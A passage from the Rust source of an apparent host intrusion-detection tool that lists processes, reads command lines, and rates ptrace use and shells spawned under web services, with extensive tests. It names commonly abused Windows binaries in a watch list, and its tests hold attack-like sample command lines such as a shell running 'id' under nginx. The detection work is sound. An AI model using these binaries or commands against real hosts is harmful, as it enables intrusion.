        crate::warn!("{} (pid {}) holds up whoever asks for its command line. Rules that go by that do not see this process{}", p.name, p.pid, others);
    }
    answer
}

/// The command line of any process, if it takes no more than a question.
#[cfg_attr(not(windows), allow(dead_code))]
pub(super) fn ask_kernel(p: &mut ProcInfo) {
    #[cfg(windows)]
    if p.cmdline.is_empty() {
        if let Some(Said::Line(l)) = in_time(p, kernel_cmdline) {
            p.cmdline = l;
        }
    }
    #[cfg(not(windows))]
    let _ = p;
}

/// On Windows the process snapshot has no command line; fetch it for the
/// handful of program names whose arguments matter.
#[cfg(windows)]
fn fill_cmdline(p: &mut ProcInfo) {
    const INTERESTING: &[&str] = &[
        "powershell",
        "pwsh",
        "cmd",
        "certutil",
        "mshta",
        "regsvr32",
        "rundll32",
        "bitsadmin",
        "vssadmin",
        "wbadmin",
        "bcdedit",
        "wmic",
        "wevtutil",
        "wscript",
        "cscript",
    ];
    if !p.cmdline.is_empty() || !INTERESTING.contains(&norm_name(&p.name).as_str()) {
        return;
    }
    match in_time(p, kernel_cmdline) {
        Some(Said::Line(l)) => p.cmdline = l,
        Some(Said::CannotSay) => ask_powershell(p),
        Some(Said::Nothing) | None => {}
    }
}

#[cfg(windows)]
fn ask_powershell(p: &mut ProcInfo) {
    let script = format!(
        "(Get-WmiObject Win32_Process -Filter \"ProcessId={}\").CommandLine",
        p.pid
    );
    if let Some(o) = crate::util::run_cmd(
        "powershell",
        &["-NoProfile", "-NonInteractive", "-Command", &script],
        std::time::Duration::from_secs(8),
    ) {
        p.cmdline = o.stdout.trim().to_string();
    }
}

#[cfg(not(windows))]
fn fill_cmdline(_p: &mut ProcInfo) {}

// ---------------------------------------------------------------- listing

#[cfg(target_os = "linux")]
pub fn list() -> Vec<ProcInfo> {
    // Anyone can start thousands of processes with command lines as long as
    // the ones kept here: past this much, only the start of each is.
    const CMDLINES: usize = 32 << 20;
    let mut kept = 0;
    let began = Instant::now();
    let users = crate::detect::accounts::uid_names();
    let mut out = Vec::new();
    let Ok(rd) = std::fs::read_dir("/proc") else {
        return out;
    };
    for e in rd.flatten() {
        let fname = e.file_name();
        let Some(pid) = fname.to_str().and_then(|s| s.parse::<u32>().ok()) else {
            continue;
        };
        if let Some(mut p) = read_proc(pid, &users) {
            if kept > CMDLINES {
                p.cmdline = crate::util::clip(&p.cmdline, 256);
            }
            kept += p.cmdline.len();
            out.push(p);
        }
    }
    memory::looked_at_all(began);
    out
}

/// So much of a command line is read: a process can make its own gigabytes
/// long.
#[cfg(target_os = "linux")]
const CMDLINE: u64 = 16_384;

#[cfg(target_os = "linux")]
fn read_cmdline(pid: u32) -> String {
    crate::util::read_capped(format!("/proc/{}/cmdline", pid), CMDLINE)
        .map(|b| one_line(&b))
        .unwrap_or_default()
}

#[cfg(target_os = "linux")]
fn one_line(cmdline: &[u8]) -> String {
    let s = String::from_utf8_lossy(cmdline).replace('\0', " ");
    crate::util::clip(s.trim(), 4096)
}

/// One process from `/proc/<pid>`, or None once it has gone.
#[cfg(target_os = "linux")]
pub fn read_proc(pid: u32, users: &HashMap<u32, String>) -> Option<ProcInfo> {
    let (mut p, running) = read_proc_only(pid, users, None)?;
    p.exe = running.map(|r| r.judge(p.ppid).0).unwrap_or_default();
    Some(p)
}

/// The same, without its program yet: that can take a moment, and the process
/// may not be there for so long. `before`: what it ran a moment ago.
#[cfg(target_os = "linux")]
fn read_proc_only(
    pid: u32,
    users: &HashMap<u32, String>,
    before: Option<&memory::Running>,
) -> Option<(ProcInfo, Option<memory::Running>)> {
    use std::os::unix::fs::MetadataExt;
    static OWN_NS: std::sync::OnceLock<(Option<PathBuf>, Option<PathBuf>)> =
        std::sync::OnceLock::new();
    let (own_ns, own_user_ns) = OWN_NS.get_or_init(|| {
        (
            std::fs::read_link("/proc/self/ns/pid").ok(),
            std::fs::read_link("/proc/self/ns/user").ok(),
        )
    });
    let dir = PathBuf::from(format!("/proc/{}", pid));
    let stat = crate::util::read_lossy(dir.join("stat"))?;
    let (name, ppid, start) = parse_stat(&stat)?;
    let cmdline = read_cmdline(pid);
    let running = memory::running(pid, before);
    let user = std::fs::metadata(&dir)
        .map(|m| {
            // A container's uids are not this host's accounts: naming
            // one would lock an unrelated host account.
            let ns = std::fs::read_link(dir.join("ns/pid")).ok();
            // With a user namespace of its own (rootless, unshare) the
            // uid seen here is the real host account.
            let uns = std::fs::read_link(dir.join("ns/user")).ok();
            if ns.is_some() && own_ns.is_some() && ns != *own_ns && uns == *own_user_ns {
                return format!("container-uid:{}", m.uid());
            }
            users
                .get(&m.uid())
                .cloned()
                .unwrap_or_else(|| m.uid().to_string())
        })
        .unwrap_or_default();
    let p = ProcInfo {
        pid,
        ppid,
        name,
        exe: String::new(),
        cmdline,
        user,
        start,
        shell: None,
    };
    Some((p, running))
}

/// Parse `/proc/<pid>/stat` into (comm, ppid, starttime).
pub fn parse_stat(stat: &str) -> Option<(String, u32, u64)> {
    let open = stat.find('(')?;
    let close = stat.rfind(')')?;
    let name = stat.get(open + 1..close)?.to_string();
    let rest: Vec<&str> = stat.get(close + 1..)?.split_whitespace().collect();
    let ppid = rest.get(1)?.parse().ok()?;
    let start = rest.get(19).and_then(|s| s.parse().ok()).unwrap_or(0);
    Some((name, ppid, start))
}

/// `/proc/<pid>/stat`: does it have a terminal (tty_nr)?
pub fn has_terminal(stat: &str) -> bool {
    let fields = stat.rfind(')').and_then(|i| stat.get(i + 1..));
    fields.is_some_and(|f| f.split_whitespace().nth(4).is_some_and(|t| t != "0"))
}

#[cfg(target_os = "macos")]
pub fn list() -> Vec<ProcInfo> {
    let mut out = Vec::new();
    let Some(a) = crate::util::cmd_stdout("/bin/ps", &["-axww", "-o", "pid=,ppid=,user=,comm="])
    else {
        return out;
    };
    let mut args: std::collections::HashMap<u32, String> = std::collections::HashMap::new();
    if let Some(b) = crate::util::cmd_stdout("/bin/ps", &["-axww", "-o", "pid=,args="]) {
        for l in b.lines() {
            let l = l.trim_start();
            if let Some((pid, rest)) = l.split_once(char::is_whitespace) {
                if let Ok(pid) = pid.parse() {
                    args.insert(pid, crate::util::clip(rest.trim(), 4096));
                }
            }
        }
    }
    for l in a.lines() {
        let mut it = l.split_whitespace();
        let (Some(pid), Some(ppid), Some(user)) = (it.next(), it.next(), it.next()) else {
            continue;
        };
        let (Ok(pid), Ok(ppid)) = (pid.parse::<u32>(), ppid.parse::<u32>()) else {
            continue;
        };
        let exe = it.collect::<Vec<_>>().join(" ");
        out.push(ProcInfo {
            pid,
            ppid,
            name: basename(&exe).to_string(),
            cmdline: args.remove(&pid).unwrap_or_default(),
            exe,
            user: user.to_string(),
            start: 0,
            shell: None,
        });
    }
    out
}

#[cfg(windows)]
pub fn list() -> Vec<ProcInfo> {
    use windows_sys::Win32::Foundation::{CloseHandle, INVALID_HANDLE_VALUE};
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W,
        TH32CS_SNAPPROCESS,
    };
    use windows_sys::Win32::System::Threading::{
        OpenProcess, QueryFullProcessImageNameW, PROCESS_QUERY_LIMITED_INFORMATION,
    };
    let mut out = Vec::new();
    // SAFETY: plain Win32 calls; every buffer is sized as documented and the
    // handles are closed before returning.
    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE {
            return out;
        }
        let mut e: PROCESSENTRY32W = std::mem::zeroed();
        e.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        if Process32FirstW(snap, &mut e) != 0 {
            loop {
                let len = e
                    .szExeFile
                    .iter()
                    .position(|&c| c == 0)
                    .unwrap_or(e.szExeFile.len());
                let name = String::from_utf16_lossy(&e.szExeFile[..len]);
                let mut exe = String::new();
                let mut start = 0;
                let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, e.th32ProcessID);
                if !h.is_null() {
                    start = created(h);
                    let mut buf = [0u16; 1024];
                    let mut n = buf.len() as u32;
                    if QueryFullProcessImageNameW(h, 0, buf.as_mut_ptr(), &mut n) != 0 {
                        exe = String::from_utf16_lossy(&buf[..n as usize]);
                    }
                    CloseHandle(h);
                }
                out.push(ProcInfo {
                    pid: e.th32ProcessID,
                    ppid: e.th32ParentProcessID,
                    name,
                    exe,
                    cmdline: String::new(),
                    user: String::new(),
                    start,
                    shell: None,
                });
                if Process32NextW(snap, &mut e) == 0 {
                    break;
                }
            }
        }
        CloseHandle(snap);
    }
    out
}

#[cfg(not(any(target_os = "linux", target_os = "macos", windows)))]
pub fn list() -> Vec<ProcInfo> {
    Vec::new()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn p(pid: u32, ppid: u32, name: &str, exe: &str, cmd: &str) -> ProcInfo {
        ProcInfo {
            pid,
            ppid,
            name: name.into(),
            exe: exe.into(),
            cmdline: cmd.into(),
            user: "www-data".into(),
            start: 1,
            shell: None,
        }
    }

    /// So that nobody hides one behind many.
    #[cfg(target_os = "linux")]
    #[test]
    fn more_arguments_than_are_read() {
        for (many, read) in [(vec!["x"; 300], 256), (vec!["-v", &"y".repeat(20_000)], 5)] {
            let mut child = std::process::Command::new("sh")
                .args(["-c", "read x"])
                .args(&many)
                .stdin(std::process::Stdio::piped())
                .spawn()
                .unwrap();
            let users = HashMap::new();
            let args = (0..500).find_map(|_| {
                std::thread::sleep(Duration::from_millis(10));
                let p = read_proc(child.id(), &users)?;
                real_arguments(&p).filter(|a| a.len() > 3)
            });
            child.kill().unwrap();
            child.wait().unwrap();
            let args = args.unwrap();
            assert_eq!(args.len(), read + 1);
            assert_eq!(args[read], CUT);
        }
    }

    #[test]
    fn arguments_one_by_one() {
        let path = r#""C:\Program Files\x.exe" "client a R:socks" """#;
        for (line, want) in [
            ("x.exe client  R:socks", &["x.exe", "client", "R:socks"][..]),
            (path, &[r"C:\Program Files\x.exe", "client a R:socks", ""]),
            (r#"x --a="b c" \"d"#, &["x", "--a=b c", "\"d"]),
            ("", &[]),
        ] {
            assert_eq!(quoted_words(line), want, "{}", line);
        }
        let mut me = p(std::process::id(), 1, "me", "", "");
        #[cfg(target_os = "linux")]
        {
            assert_eq!(real_arguments(&me), None, "another process");
            let stat = std::fs::read_to_string("/proc/self/stat").unwrap();
            me.start = parse_stat(&stat).unwrap().2;
            let own: Vec<String> = std::env::args().collect();
            assert_eq!(real_arguments(&me), Some(own));
            me.cmdline = read_cmdline(me.pid);
            assert!(real_arguments(&me).is_some());
            me.cmdline = "sh -c exec me".into();
            assert_eq!(real_arguments(&me), None, "another program");
        }
        me.pid = 0;
        assert_eq!(real_arguments(&me), None);
    }

    fn rules(f: &[Finding]) -> Vec<&str> {
        f.iter().map(|f| f.rule.as_str()).collect()
    }

    fn pinfo(pid: u32, ppid: u32, name: &str, exe: &str, user: &str) -> ProcInfo {
        ProcInfo {
            pid,
            ppid,
            name: name.into(),
            exe: exe.into(),
            user: user.into(),
            ..Default::default()
        }
    }

    #[test]
    fn ptrace_severity() {
        let cfg = Config::default();
        let sshd = pinfo(800, 1, "sshd", "/usr/sbin/sshd", "root");
        let app = pinfo(900, 1, "myapp", "/usr/bin/myapp", "alice");
        // A debugger on its own user's process: ordinary.
        let gdb = pinfo(1000, 500, "gdb", "/usr/bin/gdb", "alice");
        assert!(ptrace_finding(&gdb, &app, "attach", false, &cfg).is_none());
        // ... but not on sshd, even as root.
        let rgdb = pinfo(1001, 500, "gdb", "/usr/bin/gdb", "root");
        let f = ptrace_finding(&rgdb, &sshd, "attach", false, &cfg).unwrap();
        assert_eq!(f.rule, "proc.ptrace_attach");
        assert_eq!(f.severity, Severity::High);
        assert_eq!(f.evidence["target_process"], "sshd");
        // Root's debugger on another user's process: worth a look.
        let f = ptrace_finding(&rgdb, &app, "seize", false, &cfg).unwrap();
        assert_eq!(f.severity, Severity::Medium);
        // Writing another process's memory, or from /tmp: high.
        let tool = pinfo(1002, 500, "inject", "/usr/local/bin/inject", "alice");
        let f = ptrace_finding(&tool, &app, "process_vm_writev", true, &cfg).unwrap();
        assert_eq!(f.severity, Severity::High);
        assert!(f.title.contains("wrote into the memory of myapp"));
        // (suspicious_path judges Windows paths on Windows; ptrace is Linux-only.)
        if cfg!(unix) {
            let dropped = pinfo(1003, 500, "x", "/tmp/x", "alice");
            let f = ptrace_finding(&dropped, &app, "process_vm_readv", false, &cfg).unwrap();
            assert_eq!(f.severity, Severity::High);
        }
        // Its own child, and pid 1.
        let child = pinfo(1100, 1002, "sleep", "/usr/bin/sleep", "alice");
        assert!(ptrace_finding(&tool, &child, "seize", false, &cfg).is_none());
        let init = pinfo(1, 0, "systemd", "/usr/lib/systemd/systemd", "root");
        let f = ptrace_finding(&tool, &init, "attach", false, &cfg).unwrap();
        assert_eq!(f.severity, Severity::High);
        // Allow-listed tracers are not reported.
        let mut cfg = Config::default();
        cfg.allow.process_names = vec!["criu".into()];
        let criu = pinfo(1200, 1, "criu", "/usr/sbin/criu", "root");
        assert!(ptrace_finding(&criu, &sshd, "seize", false, &cfg).is_none());
    }

    /// Forking early and calling exec only after the next pass must not hide
    /// what was executed. But a package upgrade, or the process having
    /// exited, must not raise what was known all along.
    #[test]
    fn a_late_exec_is_looked_at_again_and_nothing_else_is() {
        let cfg = Config::default();
        let mut m = ProcMon::default();
        let web = p(10, 1, "nginx", "/usr/sbin/nginx", "nginx: worker");
        let child = p(11, 10, "nginx", "/usr/sbin/nginx", "nginx: worker");
        let nginx = |_: &ProcInfo| Some((1, 100, "nginx".to_string()));
        assert!(m
            .scan_with(&cfg, &mut [web.clone(), child], &[], nginx)
            .is_empty());
        let sh = |p: &ProcInfo| match p.pid {
            11 => Some((1, 200, "sh".to_string())),
            _ => Some((1, 100, "nginx".to_string())),
        };
        let execd = p(11, 10, "sh", "/bin/dash", "sh -c id");
        let f = m.scan_with(&cfg, &mut [web.clone(), execd.clone()], &[], sh);
        assert!(rules(&f).contains(&"proc.service_shell"), "{:?}", f);
        let quiet = |m: &mut ProcMon, q: ProcInfo, gone: bool| {
            let id = |p: &ProcInfo| if gone { None } else { sh(p) };
            let f = m.scan_with(&cfg, &mut [web.clone(), q], &[], id);
            assert!(f.is_empty(), "{:?}", f);
        };
        quiet(&mut m, execd.clone(), false);
        // dash was upgraded under it; it has exited; and back again.
        quiet(
            &mut m,
            p(11, 10, "sh", "/bin/dash (deleted)", "sh -c id"),
            false,
        );
        quiet(&mut m, p(11, 10, "sh", "", ""), true);
        quiet(&mut m, execd.clone(), false);
        // Unreadable for one pass, then something else: still noticed.
        quiet(&mut m, execd.clone(), true);
        let other = |p: &ProcInfo| Some((1, p.pid as u64 + 900, norm_name(&p.name)));
        let f = m.scan_with(&cfg, &mut [web.clone(), execd], &[], other);
        assert!(rules(&f).contains(&"proc.service_shell"), "{:?}", f);
    }

    #[test]
    fn programs_by_path_survive_upgrades() {
        let a = program_by_path("/usr/bin/dash", "sh");
        for same in [
            "/usr/bin/dash (deleted)",
            "/usr/bin/dash.dpkg-tmp (deleted)",
        ] {
            assert_eq!(program_by_path(same, "sh"), a);
        }
        assert_ne!(program_by_path("/usr/bin/bash", "sh"), a);
        assert_ne!(program_by_path("/usr/bin/dash", "x"), a);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn a_running_program_is_recognised() {
        let me = p(std::process::id(), 1, "x", "", "");
        assert!(program(&me).is_some());
        assert_eq!(program(&me), program(&me));
        assert!(program(&p(u32::MAX, 1, "x", "", "")).is_none());
    }

    #[test]
    fn a_users_own_nginx_is_not_a_service_unless_listed() {
        let mut cfg = Config::default();
        let sh = p(11, 10, "sh", "/bin/sh", "sh");
        let mine = p(10, 1, "nginx", "/home/bob/nginx", "nginx");
        let real = p(10, 1, "nginx", "/usr/sbin/nginx", "nginx: worker");
        assert!(evaluate(&sh, &[&mine], &cfg).is_empty());
        assert!(rules(&evaluate(&sh, &[&real], &cfg)).contains(&"proc.service_shell"));
        // A service the admin named counts wherever it is installed.
        cfg.detect.service_names = vec!["myapp".into()];
        let app = p(10, 1, "myapp", "/home/deploy/myapp", "myapp");
        assert!(rules(&evaluate(&sh, &[&app], &cfg)).contains(&"proc.service_shell"));
    }

    /// Anybody with an account can start a program and give it a name. That
    /// must not have the host cut off.
    #[test]
    fn a_name_alone_does_not_make_a_service() {
        let cfg = Config::default();
        let sh = p(11, 10, "sh", "/usr/bin/dash", "sh -c id");
        let shell_under = |name: &str, exe: &str, by: StartedBy| {
            let f = evaluate_by(&sh, &[&p(10, 1, name, exe, name)], &[by], &cfg);
            assert!(f.len() <= 1, "{:?}", rules(&f));
            f.into_iter().next()
        };
        use StartedBy::*;
        for exe in [
            "/usr/bin/python3.11",
            "/usr/bin/perl",
            "/usr/bin/node",
            "/usr/bin/php8.3",
            "/usr/lib64/ld-linux-x86-64.so.2",
            "/opt/python/bin/python3 (deleted)",
            // Setuid: it takes an account of the system.
            "/usr/bin/at",
            "/usr/bin/sleep",
        ] {
            for name in ["nginx", "php-fpm", "postgres", "tomcat"] {
                assert!(shell_under(name, exe, Person).is_none(), "{name} {exe}");
                for by in [System, Unsure, NotAsked] {
                    let f = shell_under(name, exe, by).unwrap();
                    assert_eq!(f.severity, Severity::High, "{name} {exe} {by:?}");
                }
            }
        }
        // The program could not be read.
        for by in [System, Person, Unsure] {
            let f = shell_under("nginx", "", by).unwrap();
            assert_eq!(f.severity, Severity::High);
            assert!(f.detail.contains("could not be read") && f.evidence.contains_key("doubt"));
        }
        // Some services are scripts.
        for (name, exe) in [
            ("gunicorn", "/usr/bin/python3.11"),
            ("gunicorn: maste", "/srv/app/venv/bin/python"),
            ("uwsgi", "/usr/bin/python3"),
            ("puma", "/usr/local/bin/ruby"),
            ("unicorn", "/usr/bin/ruby3.1"),
            ("httpd", "/bin/busybox"),
            ("php-cgi", "/usr/bin/php-cgi8.2"),
            // One program under another's name, as packages have it.
            ("httpd", "/usr/sbin/httpd-prefork"),
            ("php-fpm", "/usr/sbin/php-fpm8.2"),
            // It gave itself another name.
            ("x", "/usr/sbin/nginx"),
        ] {
            let f = shell_under(name, exe, System).unwrap();
            assert_eq!(f.severity, Severity::Critical, "{name} {exe}");
            assert!(!f.evidence.contains_key("doubt"));
            // (Not asked: nobody may forget to ask.)
            for by in [Person, Unsure, NotAsked] {
                let f = shell_under(name, exe, by).unwrap();
                assert_eq!(f.severity, Severity::High, "{name} {exe}");
                assert!(f.detail.contains("rated high, not critical"));
            }
        }
        for (name, exe) in [
            ("redis-server", "/usr/bin/redis-check-rdb"),
            ("mysqld", "/usr/sbin/mariadbd"),
            // The program counts, not the name.
            ("nginx", "/usr/sbin/exim4"),
        ] {
            let f = shell_under(name, exe, System).unwrap();
            assert_eq!(f.severity, Severity::High);
            assert!(!f.evidence.contains_key("doubt"), "{name} {exe}");
        }
        // Not a service, whatever runs it.
        for (name, exe) in [
            ("index.php", "/usr/bin/php-cgi"),
            ("python3", "/usr/bin/python3"),
            ("nginx", r"C:\Users\bob\nginx.exe"),
            ("nginx", "/Users/bob/nginx"),
        ] {
            assert!(shell_under(name, exe, System).is_none(), "{name} {exe}");
        }
        // What the admin named counts, however it runs; not for everybody.
        let mut cfg = Config::default();
        cfg.detect.service_names = vec!["node".into()];
        let app = p(10, 1, "node", "/home/deploy/bin/node", "node app.js");
        for (by, sev) in [
            (System, Severity::Critical),
            (Person, Severity::High),
            (Unsure, Severity::High),
        ] {
            assert_eq!(evaluate_by(&sh, &[&app], &[by], &cfg)[0].severity, sev);
        }
    }

    #[test]
    fn who_started_a_service() {
        use StartedBy::*;
        let boot = Some(u32::MAX);
        let unit = "0::/system.slice/nginx.service\n";
        // Accounts of the system, however they came to run it.
        let system = [0, 33, 999, 61_190, 65_534, u32::MAX - 1];
        for (n, uid) in system.into_iter().enumerate() {
            let by = who_started(&[uid; 4], 1000, Some(1000), "0::/\n", || false);
            assert_eq!(by, System, "account {n} of the list");
        }
        // People whose number is none of an ordinary account here.
        for (n, uid) in [501, 62_000].into_iter().enumerate() {
            let by = who_started(&[uid; 4], 1000, Some(uid), "0::/\n", || true);
            assert_eq!(by, Person, "account {n} of the list");
        }
        assert_eq!(
            who_started(&[0; 4], 1000, Some(0), "0::/\n", || true),
            System
        );
        let who = |uids: &[u32], first, led| who_started(uids, first, boot, unit, || led);
        assert_eq!(who(&[0, 33, 0, 33], 1000, true), System);
        // A setuid program that a person started, whatever it is called.
        assert_eq!(who(&[1, 1000, 1000, 1000], 1000, true), Unsure, "at");
        assert_eq!(who(&[1000, 0, 0, 0], 1000, false), Unsure);
        assert_eq!(who(&[], 1000, true), Unsure, "gone");
        // An ordinary account under a unit, below something else than what
        // starts services: `local` of Postfix with a filter in ~/.forward.
        assert_eq!(who(&[1000; 4], 1000, true), System);
        assert_eq!(who(&[1000; 4], 1000, false), Unsure);
        let sysv = who_started(&[500; 4], 500, boot, "0::/\n", || true);
        assert_eq!(sysv, Unsure, "CentOS 6");
        for (n, (uid, login, cgroup, by)) in [
            // From a login: over SSH, from cron, with sudo -u.
            (
                1000,
                Some(1000),
                "0::/user.slice/user-1000.slice/session-3.scope\n",
                Person,
            ),
            (1000, Some(1000), "0::/system.slice/cron.service\n", Person),
            (
                1001,
                Some(1000),
                "0::/user.slice/user-1000.slice/session-3.scope\n",
                Unsure,
            ),
            // A kernel that does not keep track of logins.
            (
                1000,
                None,
                "0::/user.slice/user-1000.slice/session-3.scope\n",
                Person,
            ),
            (1000, None, "0::/system.slice/cron.service\n", ForPeople),
            (
                1000,
                None,
                "0::/system.slice/ssh@7-192.0.2.1:22-192.0.2.2:999.service\n",
                ForPeople,
            ),
            (
                1000,
                boot,
                "0::/user.slice/user-1000.slice/user@1000.service/app.slice/x.service\n",
                Person,
            ),
            (1000, None, "0::/\n", Unsure),
            (1000, None, "", Unsure),
            // An application with an ordinary account, started at boot.
            (1000, boot, unit, System),
            (1000, None, unit, System),
            (1000, boot, "0::/web.slice/user-api.service\n", System),
            // What people with an account have these run.
            (1000, boot, "0::/system.slice/postfix.service\n", ForPeople),
            (
                1000,
                boot,
                "0::/system.slice/cron-bob-bob-0.service\n",
                ForPeople,
            ),
            (
                1000,
                boot,
                "0::/system.slice/rstudio-server.service\n",
                ForPeople,
            ),
            // `su - tomcat -c startup.sh` in a unit.
            (
                1001,
                boot,
                "0::/user.slice/user-1001.slice/session-c1.scope\n",
                Unsure,
            ),
            // `sudo podman run`, over SSH.
            (
                1001,
                Some(1000),
                "0::/machine.slice/libpod-5e1f.scope/container\n",
                System,
            ),
            (
                1000,
                boot,
                "4:cpu,cpuacct:/\n1:name=systemd:/system.slice/app.service\n",
                System,
            ),
            (
                1000,
                boot,
                "4:cpu:/\n1:name=systemd:/user.slice/user-1000.slice/session-1.scope\n",
                Person,
            ),
            // In containers.
            (1000, boot, "0::/system.slice/docker-3f0c.scope\n", System),
            (
                100_033,
                boot,
                "0::/lxc/101/ns/system.slice/apache2.service\n",
                System,
            ),
            (
                101_000,
                boot,
                "0::/lxc/101/ns/user.slice/user-1000.slice/session-9.scope\n",
                Person,
            ),
            (
                1000,
                boot,
                "0::/kubepods.slice/kubepods-pod1.slice/cri-containerd-9.scope\n",
                System,
            ),
            (1000, boot, "1:name=systemd:/docker/3f0c\n", System),
            (
                1000,
                boot,
                "0::/user.slice/user-1000.slice/user@1000.service/user.slice/libpod-1.scope\n",
                Person,
            ),
            (1000, boot, "0::/system.slice/nerdctl-0a1b.scope\n", System),
            (
                1000,
                boot,
                "0::/default/0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n",
                System,
            ),
            (1000, boot, "0::/default/0123\n", Unsure),
            // It says itself who logged in: nobody did, in a unit.
            (33, Some(33), unit, System),
            (33, Some(1000), unit, System),
            (
                1000,
                Some(1000),
                "0::/system.slice/docker-3f0c.scope\n",
                System,
            ),
            (1000, Some(1000), unit, Person),
            (1000, Some(1001), unit, Unsure),
            // The same in a cron job, of root and of somebody else.
            (33, Some(0), "0::/system.slice/cron.service\n", System),
            (33, Some(1000), "0::/system.slice/cron.service\n", ForPeople),
            (33, None, "0::/system.slice/crond.service\n", ForPeople),
            (1001, Some(0), "0::/system.slice/cron.service\n", ForPeople),
            (
                999,
                Some(0),
                "0::/system.slice/jenkins.service\n",
                ForPeople,
            ),
            // On a kernel that does not keep track of logins.
            (
                33,
                None,
                "0::/user.slice/user-1000.slice/session-3.scope\n",
                Unsure,
            ),
            (
                33,
                None,
                "0::/user.slice/user-0.slice/session-3.scope\n",
                System,
            ),
            // `sudo -u www-data`, by a person and by root.
            (
                33,
                Some(1000),
                "0::/user.slice/user-1000.slice/session-3.scope\n",
                Unsure,
            ),
            (
                33,
                Some(0),
                "0::/user.slice/user-0.slice/session-3.scope\n",
                System,
            ),
            // `su - tomcat` in a unit.
            (
                91,
                boot,
                "0::/user.slice/user-91.slice/session-c1.scope\n",
                System,
            ),
            // A build, a mail filter, a terminal: whatever the number.
            (
                999,
                boot,
                "0::/system.slice/gitlab-runner.service\n",
                ForPeople,
            ),
            (501, boot, "0::/system.slice/postfix.service\n", ForPeople),
            (0, boot, "0::/system.slice/cron.service\n", System),
            (
                1000,
                boot,
                "0::/system.slice/system-code\\x2dserver.slice/code-server@alice.service\n",
                ForPeople,
            ),
            (
                101_000,
                boot,
                "0::/lxc/101/ns/system.slice/cron.service\n",
                ForPeople,
            ),
        ]
        .into_iter()
        .enumerate()
        {
            assert_eq!(
                who_started(&[uid; 4], 1000, login, cgroup, || true),
                by,
                "case {n}: {cgroup}"
            );
        }
    }

    #[test]
    fn units_that_run_what_people_tell_them_to() {
        for unit in [
            "ssh",
            "sshd",
            "sshd@3-192.0.2.1:22-192.0.2.2:999",
            "sshd-vsock@1",
            "crond",
            "cron-bob-bob-0",
            "atd",
            "vncserver@:1",
            "vncserver-x11-serviced",
            "vsts.agent.example.pool.host1",
            "actions.runner.example-app.host1",
            "snap.amazon-ssm-agent.amazon-ssm-agent",
            "jupyter-bob",
            "exim4",
            "courier-imap-ssl",
            "condor_master",
        ] {
            assert!(runs_for_people(&format!("{unit}.service")), "{unit}");
        }
        for unit in [
            "nginx",
            "php8.2-fpm",
            "user-api",
            "courier-api",
            "crontab-ui",
            "condor-web",
            "teleport-portal",
            "sshwifty",
            "pbs-api",
            "atdata",
            "app@cron",
        ] {
            assert!(!runs_for_people(&format!("{unit}.service")), "{unit}");
        }
        assert!(!runs_for_people("cron.scope") && !runs_for_people("ssh"));
    }

    #[test]
    fn a_terminal_is_seen_in_the_process_status() {
        assert!(has_terminal("7 (a) b) S 1 7 7 34816 7 4194560 1"));
        assert!(!has_terminal("7 (python3) S 1 7 7 0 -1 4194560 1"));
        assert!(!has_terminal("7 (x"));
    }

    #[test]
    fn what_starts_services() {
        for (name, exe) in [
            ("systemd", "/usr/lib/systemd/systemd"),
            ("supervisord", "/usr/bin/python3.11"),
            ("start.sh", "/usr/bin/bash"),
            ("su", "/usr/bin/su"),
            ("apache2", "/usr/sbin/apache2"),
            ("s6-supervise", "/package/admin/s6/command/s6-supervise"),
            ("PM2 v5.3.0: God", "/usr/bin/node"),
        ] {
            assert!(starts_services(name, exe), "{name}");
        }
        for (name, exe) in [
            ("local", "/usr/lib/postfix/sbin/local"),
            ("rserver", "/usr/lib/rstudio-server/bin/rserver"),
            ("jupyterhub", "/usr/bin/python3"),
            ("slurmstepd", "/usr/sbin/slurmstepd"),
            ("", ""),
        ] {
            assert!(!starts_services(name, exe), "{name}");
        }
    }

    #[test]
    fn accounts_of_the_system_on_windows() {
        let sid = |parts: &[u32]| {
            let mut b = vec![1, parts.len() as u8, 0, 0, 0, 0, 0, 5];
            b.extend(parts.iter().flat_map(|p| p.to_le_bytes()));
            b
        };
        for ours in [&[18][..], &[19], &[20], &[80, 1, 2, 3, 4, 5], &[82, 7, 8]] {
            assert!(of_the_system(&sid(ours)), "{ours:?}");
        }
        // Local and domain accounts, and groups.
        for other in [&[21, 1, 2, 3, 1001][..], &[32, 544], &[7], &[18, 1], &[80]] {
            assert!(!of_the_system(&sid(other)), "{other:?}");
        }
        assert!(!of_the_system(&[]));
        assert!(!of_the_system(&[1, 1, 0, 0, 0, 0, 0, 16, 18, 0, 0, 0]));
    }

    /// The session manager's children run as SYSTEM; this test does not.
    #[cfg(windows)]
    #[test]
    fn a_running_process_is_asked_on_windows() {
        let me = account_of(std::process::id()).expect("its own account");
        assert_eq!((me[0], me.len()), (1, 8 + 4 * me[1] as usize));
        let all = list();
        let services = all.iter().find(|p| norm_name(&p.name) == "services");
        // (Whether another account may ask depends on its rights.)
        if let Some(sid) = services.and_then(|p| account_of(p.pid)) {
            assert!(of_the_system(&sid));
            assert_eq!(started_by(services.unwrap()), StartedBy::System);
        }
    }

    #[test]
    fn a_name_does_not_hide_the_service_above() {
        use StartedBy::*;
        let cfg = Config::default();
        let sh = p(12, 11, "sh", "/usr/bin/dash", "sh -c id");
        let php = p(
            10,
            1,
            "php-fpm8.2",
            "/usr/sbin/php-fpm8.2",
            "php-fpm: pool www",
        );
        let of = |between: &ProcInfo, by: &[StartedBy]| {
            let f = evaluate_by(&sh, &[between, &php], by, &cfg);
            assert_eq!(rules(&f), ["proc.service_shell"]);
            (f[0].severity, f[0].evidence["service"].to_string())
        };
        let php_did_it = (Severity::Critical, "php-fpm8.2".to_string());
        for name in ["nginx", "mysqld", "gunicorn"] {
            let made_up = p(11, 10, name, "/usr/bin/python3", name);
            assert_eq!(of(&made_up, &[Unsure, System]), php_did_it, "{name}");
        }
        // Gone before it could be asked about, or none of the web tier.
        let gone = p(11, 10, "php-cgi", "", "");
        assert_eq!(of(&gone, &[Unsure, System]), php_did_it);
        let db = p(11, 10, "mysqld", "/usr/sbin/mysqld", "mysqld");
        assert_eq!(of(&db, &[System, System]), php_did_it);
